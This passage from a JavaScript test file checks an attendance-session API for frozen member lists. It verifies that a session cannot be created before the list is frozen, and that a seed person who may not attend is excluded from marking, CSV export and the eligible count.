    const r = await w.h.call("POST", "/api/lists/lst_bare/attendance/sessions", { title: "No list yet", startsAt: "2026-12-05T18:00", mode: "online" }, w.jar);
    expect(r.status).toBe(409); expect(r.json.code).toBe("no_snapshot"); expect(r.json.error).toBe(ERR.noFrozenList);
  });

  test("a seed person who may not attend is never counted, listed, exported or marked", async () => {
    const w = await world(); const aid = await w.session("in_person");
    const seedKey = keyOf(w.h, w.sid, { email: SEED.emailId });
    expect((await w.h.call("POST", `/api/lists/${w.sid}/attendance/sessions/${aid}/mark`, { voterId: seedKey }, w.jar)).json.code).toBe("not_on_list");
    const sheet = (await w.h.call("GET", `/api/lists/${w.sid}/attendance/sessions/${aid}/sheet.csv`, undefined, w.jar)).text;
    expect(sheet).not.toContain("Seed Person"); expect(sheet).not.toContain("SEED-0");
    expect((await w.h.call("GET", `/api/lists/${w.sid}/attendance/sessions/${aid}`, undefined, w.jar)).json.session.counts.eligible).toBe(2);
  });
});
